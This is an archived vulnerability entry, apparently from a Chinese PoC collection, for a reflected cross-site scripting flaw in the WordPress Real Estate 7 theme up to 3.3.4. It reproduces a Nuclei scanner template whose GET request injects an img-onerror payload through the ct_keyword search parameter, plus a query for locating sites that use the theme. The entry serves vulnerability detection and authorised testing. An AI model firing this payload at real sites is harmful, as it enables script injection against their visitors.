---
title: 'wp-real-estate-xss: WordPress Real Estate 7 Theme <= 3.3.4 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: contempothemes
product: WordPress Real Estate 7
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-real-estate-xss.yaml
biupoc_url: https://poc.biu.life/ti/uOcEKTTtsuf9ygqHFE5LETcIKxl8Wf4ko1gk4MqxwpK7yyyAohJNCSAHRzCIxGM93wq7lcxxZvJsA84mpKM0wcJfPGJ0XhXxt2bvOnACMxVbn6596RJBW0FM8r76Klcn7Auz
references:
- https://vdp.patchstack.com/database/wordpress/theme/realestate-7/vulnerability/wordpress-real-estate-7-theme-3-3-4-reflected-cross-site-scripting-via-ct-additional-features-vulnerability
- https://www.cvedetails.com/version/901233/Contempothemes-Real-Estate-7-3.3.4.html
- https://wpsecurity.jp/5475/
- https://wpscan.com/vulnerability/5cd5a058-15db-4952-95d3-c335099e6cfc/
- https://ex-mi.medium.com/wordpress-real-estate-7-theme-v3-0-5-unauthenticated-reflected-xss-8dc8b8050acf
- https://seguridadwp.es/vulnerabilidades-wp/2019/07/realestate-7-xss-2-9-1-1488f62a
- https://wpscan.com/vulnerability/3416743f-fa32-4cb8-9255-4952c77a0590/
---

# wp-real-estate-xss: WordPress Real Estate 7 Theme <= 3.3.4 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uOcEKTTtsuf9ygqHFE5LETcIKxl8Wf4ko1gk4MqxwpK7yyyAohJNCSAHRzCIxGM93wq7lcxxZvJsA84mpKM0wcJfPGJ0XhXxt2bvOnACMxVbn6596RJBW0FM8r76Klcn7Auz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Real Estate 7
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Real Estate 7 premium theme for WordPress is vulnerable to Reflected Cross-Site Scripting (XSS) attack vector in versions up to, and including, v3.3.4 via the 'ct_additional_features' option due to insufficient input sanitization and output escaping. This vulnerability allows unauthenticated attackers to inject malicious JavaScript payload in the search page that execute if they can trick a user into performing an action such as clicking on a link.

## PoC

```yaml
id: wp-real-estate-xss

info:
  name: WordPress Real Estate 7 Theme <= 3.3.4 - Cross-Site Scripting
  author: Harsh
  severity: medium
  description: |
    The Real Estate 7 premium theme for WordPress is vulnerable to Reflected Cross-Site Scripting (XSS) attack vector in versions up to, and including, v3.3.4 via the 'ct_additional_features' option due to insufficient input sanitization and output escaping. This vulnerability allows unauthenticated attackers to inject malicious JavaScript payload in the search page that execute if they can trick a user into performing an action such as clicking on a link.
  reference:
    - https://www.exploitalert.com/view-details.html?id=39344
    - https://packetstormsecurity.com/files/171186/WordPress-Real-Estate-7-Theme-3.3.4-Cross-Site-Scripting.html
    - https://themeforest.net/item/wp-pro-real-estate-7-responsive-real-estate-wordpress-theme/12473778
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-79
    cpe: cpe:2.3:a:contempothemes:real_estate_7:*:*:*:*:wordpress:*:*:*
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/wp-content/themes/realestate-7/"
    product: real_estate_7
    vendor: contempothemes
  tags: packetstorm,wordpress,wp-theme,wp,xss,realestate,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?ct_keyword=%22%3E%3Cimg%20src%3Dx%20onerror%3Dprompt%28document.domain%29%3E&ct_city=0&ct_state=0&ct_zipcode=0&search-listings=true&ct_property_type=0&ct_beds=0&ct_baths=0&ct_price_from&ct_price_to"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains(body, "<img src=x onerror=prompt(document.domain)>")'
          - 'contains(body, "/wp-content/themes/realestate-7/")'
        condition: and
# digest: 490a0046304402200e13832f56a5ad7c5f60bc8b1aa64cb3254ad3fd2b70982fbce6815d4677991102201bd13205f6f5f4f05c9594be9ce8d5dac3d90fc793b85c9608ba0fe4e07d5299:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-real-estate-xss-wordpress-real-estate-7-theme-3-3-4-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-real-estate-xss-wordpress-real-estate-7-theme-3-3-4-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-real-estate-xss.yaml
- https://vdp.patchstack.com/database/wordpress/theme/realestate-7/vulnerability/wordpress-real-estate-7-theme-3-3-4-reflected-cross-site-scripting-via-ct-additional-features-vulnerability
- https://www.cvedetails.com/version/901233/Contempothemes-Real-Estate-7-3.3.4.html
- https://wpsecurity.jp/5475/
- https://wpscan.com/vulnerability/5cd5a058-15db-4952-95d3-c335099e6cfc/
- https://ex-mi.medium.com/wordpress-real-estate-7-theme-v3-0-5-unauthenticated-reflected-xss-8dc8b8050acf
- https://seguridadwp.es/vulnerabilidades-wp/2019/07/realestate-7-xss-2-9-1-1488f62a
- https://wpscan.com/vulnerability/3416743f-fa32-4cb8-9255-4952c77a0590/
